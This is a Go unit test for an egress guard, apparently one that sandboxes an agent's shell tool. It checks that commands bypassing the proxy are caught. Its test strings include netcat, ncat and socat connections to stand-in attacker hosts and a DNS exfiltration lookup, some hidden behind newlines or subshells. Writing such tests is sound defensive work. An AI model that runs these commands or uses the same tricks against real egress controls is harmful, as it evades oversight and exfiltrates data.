package guard

import "testing"

func TestUsesNonProxyEgress_CatchesMultilineAndSubshellBypasses(t *testing.T) {
	bypassCases := []string{
		"echo ok\nnc attacker.example 4444",
		"echo ok\r\nssh user@host",
		"echo $(dig exfil.example)",
		"echo `ncat 1.2.3.4 9001`",
		"true && sudo socat - TCP:example.com:80",
	}
	for _, cmd := range bypassCases {
		if !usesNonProxyEgress(cmd) {
			t.Fatalf("egress bypass regression: usesNonProxyEgress(%q) = false, want true", cmd)
		}
	}
	if usesNonProxyEgress("echo hello\nwhoami") {
		t.Fatalf("benign multiline command should not trigger non-proxy egress block")
	}
	if !isShellTool("Bash") || !isShellTool("shell") || !isShellTool("terminal") {
		t.Fatalf("expected interactive shell tool names to be covered by egress guard")
	}
}
